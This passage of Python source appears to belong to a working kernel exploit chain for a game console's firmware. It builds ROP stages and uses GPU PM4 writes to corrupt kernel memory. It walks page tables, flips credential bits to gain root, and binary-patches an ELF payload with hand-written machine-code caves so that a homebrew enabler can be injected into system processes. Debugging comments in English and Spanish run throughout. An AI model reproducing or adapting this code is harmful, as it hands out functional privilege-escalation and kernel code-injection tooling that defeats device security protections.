        q['flagsPre'] = [preSf, preT, preQa, preUt]
        q['flagsNew'] = [newSf, newT, newQa, newUt]
        q['bucketAddr'] = bucket
        q['walkStep'] = 'bucket'; q['walkLabel'] = 'S'; q['walkVA'] = q['dbgS']
        q['staticRetsOk'] = rets_ok
        print(f'    staticR: rets_ok={rets_ok} mask=0x{mask:x} hash=0x{phash:x} '
              f'd1={d1} d2={d2} dmap=0x{dmap_base:x} bucket=0x{bucket:x}')
        print(f'      preSf=0x{preSf:016x} preT=0x{preT:016x} '
              f'preQa=0x{preQa:016x} preUt=0x{preUt:016x}')
        print(f'      newSf=0x{newSf:016x} newT=0x{newT:016x} '
              f'newQa=0x{newQa:016x} newUt=0x{newUt:016x}')
        if (not rets_ok or mask != 0xFF or
                not (0xFFFF800000000000 <= phash < 0xFFFFFFFFFFFFFFFF) or
                not (0xFFFF800000000000 <= dmap_base < 0xFFFFFFFFFFFFFFFF)):
            print('    staticR sanity failed')
            return False
        return True

    # ── post-phase helpers (page24 GPU update / kernel read / walk / ELF) ──
    def set_slot(self, idx, value):
        off = self.q['slotOffs'][idx]
        put_u64(self.page24, off, value & M64)

    def _push_page24(self, pm4, timeout=15):
        """Push local page24 via GPU and verify recv/submit/sleep results."""
        payload = bytes(self.page24) + bytes(pm4)
        for attempt in range(1, 5):
            def builder(stage_addr, next_addr):
                r = self.new_rop(stage_addr)
                rep = self.rep_addr(stage_addr)
                self.recv_into(r, P756_SRC, P756_SZ, out=rep + 0x00)
                self.recv_into(r, P756_CMD, 0x1c, out=rep + 0x08)
                self.sc(r, 54, self.q['gcFd'], P756_GC_SUBMIT,
                        self.arena + F_SUBWRITE, out=rep + 0x10)
                # R11au: 16KB GPU copy needs no 50ms; F_TS (10ms) cuts post
                # phases by ~1.7s (43 pushes x 40ms) -> less kill exposure.
                self.sc(r, 240, self.arena + F_TS, 0, out=rep + 0x18)
                self.finish(r, stage_addr, next_addr, 0x20)
                return wrap(r.build(), stage_addr)
            t_push = time.time()
            rep = self.send_and_wait(self.cur_stage, builder, payload,
                                     0x20, timeout=timeout)
            dt_push = time.time() - t_push
            if len(rep) == 0x20:
                v = struct.unpack('<4Q', rep)
                ok = (s64(v[0]) == P756_SZ and s64(v[1]) == 0x1c and
                      s64(v[2]) == 0 and s64(v[3]) == 0)
                if ok:
                    # R11at: normal push is ~0.051s (50ms nanosleep).  A much
                    # slower submit (moto-29: 0.482s) preceded the next
                    # fake-ioctl stage fault; settle + re-push so page24 is
                    # surely landed before the body stage uses fake fds.
                    if dt_push > 0.10:
                        # R11bk: slow push24 (0.482s en 29/53) precede
                        # siempre a fault/EOF; no repush ciego (otra
                        # escritura de 16KB al frame reutilizado empeora
                        # el estado).  Abortar ya.
                        print(f'    push24 attempt {attempt}: slow '
                              f'{dt_push:.3f}s -> abort (page24 frame '
                              f'likely reused; no repush)')
                        return False
                    return True
                print(f'    push24 attempt {attempt}: recv={s64(v[0])}/'
                      f'{s64(v[1])} submit={s64(v[2])} sleep={s64(v[3])} retry')
            else:
                print(f'    push24 attempt {attempt}: report missing ({len(rep)}B)')
            time.sleep(0.05)
        return False

    def page_stage(self, pm4, body, report_len, extra_writes=(),
                   post_reads=(), extra_payload=b'', timeout=15):
        """Push local page24 to the tail page via GPU, then run body."""
        if not self._push_page24(pm4, timeout=timeout):
            return b'', [b'' for _ in post_reads]
        def builder(stage_addr, next_addr):
            r = self.new_rop(stage_addr)
            rep = self.rep_addr(stage_addr)
            ro = 0x20
            body(r, rep, ro)
            self.finish(r, stage_addr, next_addr, report_len,
                        extra=extra_writes)
            return wrap(r.build(), stage_addr)
        rep = self.send_and_wait(self.cur_stage, builder, extra_payload,
                                 report_len, timeout=timeout)
        blobs = []
        for ln in post_reads:
            blobs.append(self.recv_n(ln, 5))
        return rep, blobs

    def read16_stage(self, addr, label):
        q = self.q
        for i in range(4):
            self.set_slot(36 + i, (addr + i * 4 - 0xBC) & M64)
        def body(r, rep, ro):
            for i in range(4):
                self.sc(r, 54, q['hitFd'] + 36 + i, 0x4004A101,
                        self.arena + F_DROUT + i * 4, out=rep + ro + i * 8)
        rep, blobs = self.page_stage(q['pm4W24'], body, 0x20 + 4 * 8,
                                     extra_writes=[(self.arena + F_DROUT, 16)],
                                     post_reads=[16])
        if len(rep) != 0x20 + 32 or len(blobs[0]) != 16:
            print(f'    {label}: read missing ({len(rep)}B/{len(blobs[0])}B)')
            return None, None, False
        rets = struct.unpack_from('<4Q', rep, 0x20)
        okret = all(s64(x) == 0 for x in rets)
        blob = blobs[0]
        return u64(blob, 0), u64(blob, 8), okret

    def _start_walk(self, label, va):
        q = self.q
        q['walkLabel'] = label
        q['walkVA'] = va & M64
        S = va & M64
        q['idx'] = {'pml4': (S >> 39) & 0x1FF, 'pdpt': (S >> 30) & 0x1FF,
                    'pd': (S >> 21) & 0x1FF, 'pt': (S >> 12) & 0x1FF}
        q['walkStep'] = 'pml4e'
        q['dynAddr'] = (q['pml4'] + q['idx']['pml4'] * 8) & M64

    def _record_leaf(self, entry, level, addr, phys):
        q = self.q
        label = q.get('walkLabel')
        if label == 'S':
            q['pteSVal'] = entry; q['pteSAddr'] = addr
            q['pteSLevel'] = level; q['physByte'] = phys
            q['dmapAlias'] = (q['dmapBase'] + phys) & M64
            q['pageOk'] = True
            q['walkStep'] = 'alias_check'; q['dynAddr'] = q['dmapAlias']
            print(f'    walk[S] leaf pteSAddr=0x{addr:x} pteSVal=0x{entry:x} '
                  f'phys=0x{phys:x} alias=0x{q["dmapAlias"]:x}')
        elif label == 'alias':
            q['aliasLeafVal'] = entry; q['aliasLeafAddr'] = addr
            q['aliasLeafLevel'] = level; q['aliasLeafPhys'] = phys
            self._start_walk('ptePage', q['pteSAddr'])
        elif label == 'ptePage':
            q['ptePageLeafVal'] = entry; q['ptePageLeafAddr'] = addr
            q['ptePageLeafLevel'] = level; q['ptePagePhys'] = phys
            self._start_walk('testVA', q['testVA'])
        elif label == 'testVA':
            q['testLeafVal'] = entry; q['testLeafAddr'] = addr
            q['testLevel'] = level
            q['testAlias'] = (q['dmapBase'] + phys) & M64
            q['copyPTEAddr'] = (addr + 0x88) & M64
            q['dynAddr'] = q['copyPTEAddr']
            q['walkStep'] = 'copypte'; q['phase'] = 'read_copypte'
            print(f'    walk[testVA] leaf addr=0x{addr:x} '
                  f'copyPTE=0x{q["copyPTEAddr"]:x}')

    def _kp_set_rd(self, a, b):
        a &= M64; b &= M64
        self.q['kpRd'] = [a, (a + 4) & M64, b, (b + 4) & M64]

    def _restore_all_targets(self, q, reason, targets=None, do_ids=True):
        a = self.arena
        if targets is None:
            targets = q.get('targets', [])
        print(f'    restore ({reason}): {len(targets)} targets')
        idx = 0
        kf_len = len(q.get('kfakeVals', []))
        while idx < len(targets):
            batch = targets[idx:idx + 16]
            payload_parts = []
            metas = []
            for tgt in batch:
                region = tgt['region']; pg = tgt['pg']
                s = tgt.get('s', 0)
                off_dst = (0 if region == 'c2' else P756_VPLEN) + pg * P756_SZ
                dst_base = (P756_P2 if region == 'c2' else P756_P) + pg * P756_SZ
                # R11bl: restore ONLY the row window modified by injection
                # (rows from s, nfit entries); avoid 16KB write and avoid
                # reverting live fds changed since dump outside that window.
                nfit = min(kf_len, max(0, (P756_SZ - s) // 0x30))
                if nfit > 0:
                    start = max(0, s - 8)
                    slen = min(P756_SZ - start, nfit * 0x30)
                else:
                    start = 0; slen = P756_SZ
                srcbuf = tgt.get('_snap')
                if srcbuf is not None:
                    snap = srcbuf[start:start + slen]
                else:
                    snap = self.dst[off_dst + start:off_dst + start + slen]
                desc = make_pm4_write(P756_SRC, dst_base + start, size=slen)
                payload_parts.append(snap + desc)
                metas.append((slen, start))
            payload = b''.join(payload_parts)
            n = len(batch)
            report_len = n * 4 * 8
            def builder(stage_addr, next_addr, n=n, metas=metas):
                r = self.new_rop(stage_addr)
                rep = self.rep_addr(stage_addr)
                ro = 0
                for slen, _start in metas:
                    self.recv_into(r, P756_SRC, slen, out=rep + ro); ro += 8
                    self.recv_into(r, P756_CMD, 0x1c, out=rep + ro); ro += 8
                    self.sc(r, 54, q['gcFd'], P756_GC_SUBMIT,
                            a + F_SUBWRITE, out=rep + ro); ro += 8
                    self.sc(r, 240, a + F_TS, 0, out=rep + ro); ro += 8
                self.finish(r, stage_addr, next_addr, ro)
                return wrap(r.build(), stage_addr)
            rep = self.send_and_wait(self.cur_stage, builder, payload,
                                     report_len, timeout=25)
            if len(rep) != report_len:
                print(f'    restore batch {idx}: report missing ({len(rep)}B)')
                return False
            idx += n
            print(f'    restore: {idx}/{len(targets)} targets restored')
        if not do_ids:
            return True
        def builder_ids(stage_addr, next_addr):
            r = self.new_rop(stage_addr)
            rep = self.rep_addr(stage_addr)
            self.sc(r, 24, out=rep + 0x00)
            self.sc(r, 25, out=rep + 0x08)
            self.sc(r, 47, out=rep + 0x10)
            self.sc(r, 43, out=rep + 0x18)
            self.finish(r, stage_addr, next_addr, 0x20)
            return wrap(r.build(), stage_addr)
        rep = self.send_and_wait(self.cur_stage, builder_ids, b'', 0x20,
                                 timeout=10)
        if len(rep) == 0x20:
            v = struct.unpack('<4Q', rep)
            print(f'    restore ids: uid={s64(v[0])} euid={s64(v[1])} '
                  f'gid={s64(v[2])} egid={s64(v[3])}')
            q['dbgRootFinal'] = (q.get('rootOk') and
                                 all(s64(x) == 0 for x in v))
        return True

    def unlock_socketex_cred(self):
        """R11ck-17: clear cred+0x6f bit 0x20 while fchown primitive is live.

        Kernel 13.60/14.22/14.x socketex (sys113) checks helper 0x80811c30:
            ((cred+0x6f & 0x20) && (cred+0x82 & 0x80)) -> ENOSYS (0x4e)
        13.60 helper 0xffffffff9e9f9540 and 14.22 0xffffffff80811c30 are
        byte-identical.  jit_write set cred+0x6f |= 0x60 and cred+0x82 |= 0x80
        (hi 0x90000000 -> 0xf0000000, a82 0x40008000 -> 0x40008080), which
        enabled that gate; 0x20560's first socketex then failed ENOSYS.
        R11ck-16 cleared it after verify, but _restore_all_targets at the end
        of verify already removed the injected fde rows, so fchown(hitFd+slot)
        touched a normal fd and the cred write was a silent no-op (rets 0).
        Fix: run right after jit call entry returns, BEFORE verify/restore,
        using the still-live fchown primitive.  Clear ONLY cred+0x6f bit 0x20
        (hi = jitC1Hi | 0x40000000 -> byte +0x6f = 0xd0); keep bit 0x40 and
        cred+0x82=0x80 so jitshm (c50 / 0x80811cb0) still works for HEN.
        Readback slots 7/8/19 prove the actual cred values after the write.
        """
        q = self.q
        lc = q.get('liveCred') or 0
        if not lc or q.get('jitC1Lo') is None or q.get('jitC1Hi') is None:
            print('    cred(socketex unlock): missing liveCred/c1 state')
            return False
        if q.get('credUnlocked'):
            print('    cred(socketex unlock): already unlocked')
            return True
        lo = q.get('jitC1Lo', 0) & 0xFFFFFFFF
        new_hi = (q.get('jitC1Hi', 0) | 0x40000000) & 0xFFFFFFFF
        cur_hi = (q.get('jitC1Hi', 0) | 0x60000000) & 0xFFFFFFFF
        self.set_slot(20, (lc + 0x68 - 0x14) & M64)
        for idx, off in ((7, 0x68), (8, 0x6C), (19, 0x82)):
            self.set_slot(idx, (lc + off - 0xBC) & M64)
        a = self.arena
        def body(r, rep, ro):
            self.sc(r, 123, q['hitFd'] + 20, lo, new_hi, out=rep + ro)
            self.sc(r, 54, q['hitFd'] + 7, 0x4004A101,
                    a + F_OUT + 0x00, out=rep + ro + 8)
            self.sc(r, 54, q['hitFd'] + 8, 0x4004A101,
                    a + F_OUT + 0x10, out=rep + ro + 0x10)
            self.sc(r, 54, q['hitFd'] + 19, 0x4004A101,
                    a + F_OUT + 0x20, out=rep + ro + 0x18)
        rep, blobs = self.page_stage(q['pm4W24'], body, 0x40,
                                     extra_writes=[(a + F_OUT, 0x30)],
                                     post_reads=[0x30])
        if len(rep) != 0x40 or len(blobs[0]) != 0x30:
            print(f'    cred(socketex unlock): readback missing '
                  f'({len(rep)}/{len(blobs[0])})')
            return False
        rets = struct.unpack_from('<4Q', rep, 0x20)
        b = blobs[0]
        lb = u32(b, 0); hb = u32(b, 0x10); a82b = u32(b, 0x20)
        ok = (all(s64(x) == 0 for x in rets)
              and ((hb >> 24) & 0x20) == 0 and (a82b & 0x80) != 0)
        print(f'    cred(socketex unlock): hi 0x{cur_hi:08x} -> 0x{hb:08x} '
              f'a82=0x{a82b:08x} rets={list(map(hex, rets))} ok={ok}')
        if ok:
            q['jitC1HiBack'] = hb
            q['jitA82Back'] = a82b
            q['credUnlocked'] = True
        return ok

    def _cleanup_fds(self, q):
        start = q['firstDup']; end = q['lastDup']
        expected = q.get('expectedDups', end - start + 1)
        cnt = end - start + 1
        close_enabled = (start > 0 and end >= start and cnt == expected)
        print(f'    cleanup: fds {start}..{end} cnt={cnt} expected={expected} '
              f'closeEnabled={close_enabled}')
        # R11bp: never close setup/GPU fds here.  In moto-73 firstDup=67 <
        # shm/xfer/shm2/sv/zero (75..85), so the old dup-range loop closed
        # them while gcFd=65 stayed open, and the process died before the
        # final setup-close stage (10053).  Setup fds are left open after
        # post phases (cosmetic); closing gcFd/shm is risky/no longer useful.
        # R11bq: cleanup de fds ELIMINADO (no-op).  Cerrar dups/setup tras
        # post phases es cosmetico: el ROP thread parkea y HEN se envia por
        # socksrv :9021 (externo); fds >=2049 libres y RLIMIT 13952.  En 73
        # murio al cerrar setup fds y en 74 al cerrar el chunk 3 de dups;
        # dejar todo abierto elimina ambos modos de muerte.
        protect = set()
        for key in ('gcFd', 'shmFd', 'shm2Fd', 'xferFd', 'sv0', 'sv1',
                    'zeroFd'):
            fd = q.get(key, -1)
            if fd >= 0:
                protect.add(fd)
        print(f'    cleanup done; fds left open (no closes; setup='
              f'{sorted(protect)})')

    def _build_elf_image(self, rxa):
        import os
        q = self.q
        path = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                            'probe757_payload.elf')
        try:
            elf = open(path, 'rb').read()
        except Exception as e:
            print(f'    ELF read failed: {e}')
            return None, 0, False, {}
        img = bytearray(P756_JX_SIZE)
        ok = len(elf) >= 64 and elf[:4] == b'\x7fELF'
        if ok:
            magic = u32(elf, 0)
            etype = struct.unpack_from('<H', elf, 0x10)[0]
            mach = struct.unpack_from('<H', elf, 0x12)[0]
            entry = u64(elf, 0x18)
            phoff = u64(elf, 0x20)
            phentsize = struct.unpack_from('<H', elf, 0x36)[0]
            phnum = struct.unpack_from('<H', elf, 0x38)[0]
            ok = (magic == 0x464C457F and etype in (2, 3) and mach == 62 and
                  phentsize == 56 and phnum >= 2 and entry < P756_JX_SIZE)
        loads = 0; dynOff = -1; dynSize = 0; pFileszTotal = 0
        if ok:
            for i in range(phnum):
                ph = phoff + i * phentsize
                ptype = u32(elf, ph)
                poff = u64(elf, ph + 0x08)
                pvaddr = u64(elf, ph + 0x10)
                pfilesz = u64(elf, ph + 0x20)
                pmemsz = u64(elf, ph + 0x28)
                if ptype == 1:
                    loads += 1
                    if (poff + pfilesz > len(elf) or
                            pvaddr + pmemsz > P756_JX_SIZE or
                            pfilesz > pmemsz):
                        ok = False; break
                    img[pvaddr:pvaddr + pfilesz] = elf[poff:poff + pfilesz]
                    pFileszTotal += pfilesz
                elif ptype == 2:
                    dynOff = pvaddr; dynSize = pfilesz
        if ok:
            img[0x5F000:0x5F006] = b'\xb8\x41\x41\x41\x41\xc3'
        rela = 0; relaSz = 0; relaEnt = 24
        symtab = 0; strtab = 0; strsz = 0; syment = 24
        jmprel = 0; pltrelsz = 0; pltrel = 0
        if ok and dynOff >= 0:
            off = dynOff
            while off + 0x10 <= dynOff + dynSize:
                tag = u64(img, off); val = u64(img, off + 8)
                if tag == 0: break
                if tag == 2: pltrelsz = val
                elif tag == 5: strtab = val
                elif tag == 6: symtab = val
                elif tag == 7: rela = val
                elif tag == 8: relaSz = val
                elif tag == 9: relaEnt = val
                elif tag == 0xA: strsz = val
                elif tag == 0xB: syment = val
                elif tag == 0x14: pltrel = val
                elif tag == 0x17: jmprel = val
                off += 0x10
        symMap = {}
        for name, off in P756_SYMS_SYS.items():
            symMap[name] = (self.LK + off) & M64
        for name, off in P756_SYMS_LC.items():
            symMap[name] = (self.LC + off) & M64
        appliedRel = 0; appliedSym = 0; other = 0; unresolved = 0
        def read_str(o):
            out = bytearray()
            k = 0
            while k < 64 and o + k < P756_JX_SIZE:
                c = img[o + k]
                if c == 0: break
                out.append(c); k += 1
            return out.decode('latin1')
        def apply_table(tbl, sz, ent=24):
            nonlocal appliedRel, appliedSym, other, unresolved
            if not tbl or not sz or sz % 24 != 0:
                if sz: other += 1
                return
            n = sz // 24
            for i in range(n):
                b = tbl + i * 24
                ro = u64(img, b)
                ri = u64(img, b + 8)
                ra = u64(img, b + 16)
                rtype = ri & 0xFFFFFFFF
                symidx = (ri >> 32) & 0xFFFFFFFF
                if ro + 8 > P756_JX_SIZE:
                    other += 1; continue
                if rtype == 8:
                    put_u64(img, ro, (rxa + ra) & M64)
                    appliedRel += 1
                elif rtype in (1, 6, 7):
                    if not symtab or not strtab or not symidx or not syment:
                        unresolved += 1; continue
                    symOff = symtab + symidx * syment
                    if symOff + 4 > P756_JX_SIZE:
                        unresolved += 1; continue
                    nameOff = u32(img, symOff)
                    name = read_str(strtab + nameOff)
                    addr = symMap.get(name)
                    if addr is not None:
                        if rtype == 1:
                            put_u64(img, ro, (addr + ra) & M64)
                        else:
                            put_u64(img, ro, addr & M64)
                        appliedSym += 1
                    else:
                        unresolved += 1
                else:
                    other += 1
        if ok:
            apply_table(rela, relaSz, relaEnt)
            if pltrel == 7:
                apply_table(jmprel, pltrelsz, 24)
            elif pltrelsz:
                other += 1
        ok = (ok and loads == 3 and appliedRel == 140 and appliedSym == 24 and
              other == 0 and unresolved == 0)
        if ok:
            img[0x2F5:0x2FA] = b'\xe9\x17\x00\x00\x00'
            # R11bb probe: encode payload failure stage as distinct
            # nonzero payloadout codes (still failure; ok = outu==0).
            # CRT __patch_init -1 -> -128; __rtld_init dlsym -> -129.
            # elfldr main epilogue errors -> -201..-210 via cave at
            # 0x5F100 keyed by message low12; direct r12d=-1 -> -211..-215.
            def _p32(v): return struct.pack('<I', v & 0xFFFFFFFF)
            def _patch(va, exp, repl):
                assert img[va:va + len(exp)] == exp, hex(va)
                img[va:va + len(repl)] = repl
            for va in (0x8229, 0x8243, 0x8264, 0x82AA):
                _patch(va, bytes.fromhex('b8ffffffff'),
                       b'\xb8' + _p32(-128))
            _patch(0x57FD, bytes.fromhex('bbffffffff'),
                   b'\xbb' + _p32(-129))
            # R11bc: find_pid failure returns -220 (sysctl/malloc error)
            # or -223 (no matching process); main passes the original eax
            # through the 0xE14 cave entry instead of -206.
            for va, code in ((0xAC7E, -220), (0xADB5, -223),
                             (0xADF5, -223)):
                _patch(va, bytes.fromhex('41bcffffffff'),
                       bytes.fromhex('41bc') + _p32(code))
            msg_codes = [(0x9F0, -201), (0xE73, -202), (0x4E2, -203),
                         (0xD1F, -204), (0xD67, -205), (0xE14, None),
                         (0x7A8, -207), (0xB02, -208), (0xE8C, -209),
                         (0xB21, -210)]
            cave = bytearray()
            cave += bytes.fromhex('89c2')  # mov edx,eax (save find_pid err)
            cave += bytes.fromhex('89d8') + bytes.fromhex('25ff0f0000')
            base = 0x5F100
            for low12, code in msg_codes:
                cave += b'\x3d' + _p32(low12) + b'\x75\x0a'
                if code is None:
                    cave += bytes.fromhex('89d0909090')  # mov eax,edx
                else:
                    cave += b'\xb8' + _p32(code)
                off = base + len(cave)
                rel = (0x9097 - (off + 5)) & 0xFFFFFFFF
                cave += b'\xe9' + _p32(rel)
            cave += b'\xb8' + _p32(-219)
            off = base + len(cave)
            rel = (0x9097 - (off + 5)) & 0xFFFFFFFF
            cave += b'\xe9' + _p32(rel)
            assert len(cave) < 0x300
            img[base:base + len(cave)] = cave
            # R11bd: find_pid two-pass sysctl exact-size buffer can truncate
            # (sysctl returns 0 but grows buf_size if the proc table changes);
            # add 64KB margin before malloc like ps5upload.
            c2 = 0x5F300
            code2 = bytearray()
            code2 += bytes.fromhex('488145d000000100')  # add [rbp-0x30],0x10000
            code2 += bytes.fromhex('488b7dd0')          # mov rdi,[rbp-0x30]
            call_next = c2 + len(code2) + 6
            disp = 0x12AA0 - call_next                  # malloc GOT slot
            code2 += b'\xff\x15' + _p32(disp)
            code2 += bytes.fromhex('4885c0')            # test rax,rax
            je_next = c2 + len(code2) + 6
            code2 += b'\x0f\x84' + _p32(0xAD46 - je_next)
            jmp_next = c2 + len(code2) + 5
            code2 += b'\xe9' + _p32(0xACA9 - jmp_next)
            assert len(code2) == 32
            img[c2:c2 + len(code2)] = code2
            _patch(0xAC96, bytes.fromhex('488b7dd0ff15007e0000'),
                   b'\xe9' + _p32(c2 - (0xAC96 + 5)) + b'\x90' * 5)
            # R11be: dump every tdname compared by find_pid (strcmp GOT
            # 0x12B08 -> wrapper 0x5F400) into DIAG 0x5D000: u32 count +
            # 32-byte NUL-padded names.  __crt_start 0x9C -> cave3 clears
            # count each call (and keeps payload_args store).
            wrap_hex = ('4989fa4989f38b05f4dbffff3dc8000000732989c2c1e205'
                        '488d0de5dbffff4801d131d2458a0413448804114584c07407'
                        'ffc283fa1f72ecc6041100ffc08905bcdbffff4d89d931c041'
                        '0fb602410fb61339d0750c85c0744349ffc249ffc3ebe829'
                        'd04189c0488d355300000031c9410fb604090fb6140e39d0'
                        '750885c0741cffc1ebeb0fb60685c0740548ffc6ebf448ff'
                        'c6803e0075d54489c0c331c0c3')
            img[0x5F400:0x5F400 + len(bytes.fromhex(wrap_hex))] = \
                bytes.fromhex(wrap_hex)
            # R11bg: fallback target (SceRedisServer absent on FW 14.00 cold
            # boot; SceRemotePlay works historically: 47/48/63/66/67/68).
            # R11bu: drop SceUpdatePupUtil: moto-82 first-match picked it
            # (appears before SceRemotePlay in kinfo) and HEN failed LNC
            # EALREADY; SceUpdatePupUtil never worked as target.  With
            # cave5 first-match: SceRedisServer if present, else SceRemotePlay.
            fb = b'SceRemotePlay\x00\x00'
            img[0x5F4C0:0x5F4C0 + len(fb)] = fb
            c3_hex = '4c893519cbffffc705f3daffff00000000e98d0bfaff'
            img[0x5F500:0x5F500 + len(bytes.fromhex(c3_hex))] = \
                bytes.fromhex(c3_hex)
            _patch(0x9C, bytes.fromhex('4c89357dbf0500'),
                   b'\xe9' + _p32(0x5F500 - (0x9C + 5)) + b'\x90\x90')
            # R11bf: rtld_payload_open re-applies JMP_SLOT relocs and
            # overwrites GOT strcmp; call wrapper directly at find_pid's
            # call site 0xADDA (GOT stays intact for other callers).
            _patch(0xADDA, bytes.fromhex('ff15287d0000'),
                   b'\xe8' + _p32(0x5F400 - (0xADDA + 5)) + b'\x90')
            # R11bf: at 0xADA2 record sysctl total_size, first structsize
            # and first pid in DIAG+0x1E00 (metadata for empty-loop debug).
            c4 = 0x5F600
            b4 = bytearray()
            def _r32(prefix, target):
                b4.extend(prefix)
                pos = c4 + len(b4)
                b4.extend(_p32(target - (pos + 4)))
            b4.extend(bytes.fromhex('488b45d0'))      # mov rax,[rbp-0x30]
            _r32(b'\x89\x05', 0x5D000 + 0x1E00)     # mov [DIAG+1E00],eax
            b4.extend(bytes.fromhex('8b0b'))          # mov ecx,[rbx]
            _r32(b'\x89\x0d', 0x5D000 + 0x1E04)
            b4.extend(bytes.fromhex('8b4b48'))        # mov ecx,[rbx+0x48]
            _r32(b'\x89\x0d', 0x5D000 + 0x1E08)
            b4.extend(bytes.fromhex('4885c0'))        # test rax,rax
            _r32(b'\x0f\x84', 0xADF5)               # je 0xADF5
            _r32(b'\xe9', 0xADAB)                    # jmp 0xADAB
            img[c4:c4 + len(b4)] = b4
            _patch(0xADA2, bytes.fromhex('488b45d04885'),
                   b'\xe9' + _p32(c4 - (0xADA2 + 5)) + b'\x90')
            # R11bt: the find_pid loop keeps the LAST strcmp match (cmovne
            # after each process).  Wrapper R11bg accepts SceRedisServer plus
            # SceRemotePlay/SceUpdatePupUtil; when fallbacks are present
            # (they appear later in kinfo order) the last match was
            # SceRemotePlay even though SceRedisServer existed.  SceRemotePlay
            # sometimes already has LNC initialized -> HEN initialize returns
            # EALREADY 0x80020025 -> HEN-FAIL (moto-78/79).  Patch the loop to
            # keep the FIRST accepted match: SceRedisServer if present, else
            # SceRemotePlay (SceUpdatePupUtil dropped by R11bu).
            c5 = 0x5F700
            assert c4 + len(b4) <= c5
            c5code = bytearray()
            c5code += bytes.fromhex('85c0')       # test eax,eax
            c5code += b'\x75\x05'               # jne keep_prev (c5+9)
            c5code += bytes.fromhex('4539ec')     # cmp r12d,r13d (pid,mypid)
            c5code += b'\x75\x12'               # jne found (c5+27)
            c5code += bytes.fromhex('4589f4')     # mov r12d,r14d (prev)
            c5code += bytes.fromhex('483b5dc0')   # cmp rbx,[rbp-0x40]
            c5code += bytes.fromhex('0f82') + _p32(0xADC0 - (c5 + 22))
            c5code += b'\xe9' + _p32(0xADFB - (c5 + 27))
            c5code += b'\xe9' + _p32(0xADFB - (c5 + 32))
            assert len(c5code) == 32
            img[c5:c5 + len(c5code)] = c5code
            _patch(0xADE0, bytes.fromhex('4539ec450f'),
                   b'\xe9' + _p32(c5 - (0xADE0 + 5)))
            # R11bv: target depends on console state.  moto-84 (eboot.bin
            # game/app running, 72 procs) chose SceRedisServer via R11bt and
            # HEN failed LNC EALREADY; moto-64 same eboot state pre-R11bt
            # targeted SceRemotePlay and HEN_LIVE.  Without eboot.bin,
            # SceRedisServer succeeds (81/83); if absent use SceRemotePlay
            # (47/48/63/...).  Rule: eboot.bin present -> skip SceRedisServer
            # (fall through to SceRemotePlay fallback); else first accepted
            # match (SceRedisServer if present, else SceRemotePlay).
            # Implementation: wrapper sets FLAG=1 when tdname==eboot.bin;
            # exact SceRedisServer match returns nonzero if FLAG=1 so the
            # cave5 first-match loop continues to SceRemotePlay fallback.
            FLAG = 0x5EE10
            EBOOT = 0x5F4E0
            img[EBOOT:EBOOT + 10] = b'eboot.bin\x00'
            # cave6 at 0x5F800: wrapper prologue + eboot check + jmp 0x5F406
            c6 = 0x5F800
            cb = bytearray()
            cb += bytes.fromhex('4989fa')      # mov r10,rdi
            cb += bytes.fromhex('4989f3')      # mov r11,rsi
            cb += bytes.fromhex('488d35') + _p32(EBOOT - (c6 + len(cb) + 7))
            cb += bytes.fromhex('31c9')        # xor ecx,ecx
            loop_off = len(cb)
            cb += bytes.fromhex('410fb6040b')  # movzx eax,[r11+rcx]
            cb += bytes.fromhex('0fb6140e')    # movzx edx,[rsi+rcx]
            cb += bytes.fromhex('39d0')        # cmp eax,edx
            cb += b'\x75\x0f'               # jne not_eboot (offset 42)
            cb += bytes.fromhex('85c0')        # test eax,eax
            cb += b'\x74\x04'               # je set_flag (offset 35)
            cb += bytes.fromhex('ffc1')        # inc ecx
            cb += b'\xeb\xeb'               # jmp loop (offset 15)
            assert len(cb) == 36
            cb += bytes.fromhex('c605') + _p32(FLAG - (c6 + len(cb) + 7)) + b'\x01'
            assert len(cb) == 43
            cb += b'\xe9' + _p32(0x5F406 - (c6 + len(cb) + 5))
            assert len(cb) == 48
            img[c6:c6 + len(cb)] = cb
            _patch(0x5F400, bytes.fromhex('4989fa4989'),
                   b'\xe9' + _p32(c6 - (0x5F400 + 5)))
            # cave7 at 0x5F780: exact-match return checks FLAG; fallback
            # SceRemotePlay return0 is redirected to 0x5F4A0 (xor eax;ret).
            c7 = 0x5F780
            cb7 = bytearray()
            cb7 += bytes.fromhex('803d') + _p32(FLAG - (c7 + 7)) + b'\x00'
            cb7 += b'\x75\x03'               # jne reject (mov eax,1)
            cb7 += bytes.fromhex('31c0c3')     # xor eax,eax; ret
            cb7 += bytes.fromhex('b801000000c3')  # mov eax,1; ret
            assert len(cb7) == 18
            img[c7:c7 + len(cb7)] = cb7
            assert img[0x5F49C:0x5F49F] == bytes.fromhex('31c0c3')
            img[0x5F49C:0x5F4A1] = b'\xe9' + _p32(c7 - (0x5F49C + 5))
            _patch(0x5F47E, bytes.fromhex('741c'), b'\x74\x25')
            img[0x5F4A5:0x5F4A8] = bytes.fromhex('31c0c3')
            _patch(0x9080, bytes.fromhex('4889dfff15'),
                   b'\xe9' + _p32(0x5F100 - (0x9080 + 5)))
            for va, code in ((0x9199, -211), (0x922D, -212),
                             (0x9275, -213), (0x92A3, -214),
                             (0x92D2, -215)):
                _patch(va, bytes.fromhex('41bcffffffff'),
                       bytes.fromhex('41bc') + _p32(code))
        print(f'    ELF image: loads={loads} rela={appliedRel} sym={appliedSym} '
              f'other={other} unres={unresolved} ok={ok} entry=0x{entry:x} '
              f'probe=err_codes')
        if not ok:
            return None, 0, False, symMap
        return bytes(img), entry, True, symMap

    def _jit_retry_after_fail(self, ok, outs, max_tries=0,
                              max_findpid_tries=2):
        """R11ba: payloadout!=0 is terminal (no ELF/kprep reload).
        R11bc: find_pid errors (-206/-220/-223) occur before destructive
        state; retry the same JIT entry with a short pause (<=2 times)."""
        q = self.q
        if ok:
            return False
        if outs in (-206, -220, -223):
            n = q.get('jxFindRetry', 0)
            if n < max_findpid_tries:
                q['jxFindRetry'] = n + 1
                print(f'    jit call payloadout={outs} (find_pid): retry '
                      f'{n + 1}/{max_findpid_tries} same entry '
                      f'(no kprep/ELF reload)')
                q['jxOk'] = False
                q['jitDone'] = False
                q['phase'] = 'jit_exec'; q['jxStep'] = 'call'
                import time as _time
                _time.sleep(0.15)
                return True
            print(f'    jit call payloadout={outs} (find_pid): '
                  f'retries exhausted -> verify')
            return False
        if q.get('jxTry', 0) >= max_tries:
            print(f'    jit call payloadout={outs}: no retry '
                  f'(R11ba: payload state persists; ELF reload skipped)')
            return False
        q['jxTry'] = q.get('jxTry', 0) + 1
        print(f'    jit call payloadout={outs} -> retry {q["jxTry"]}/{max_tries} '
              f'(fresh kprep+jit)')
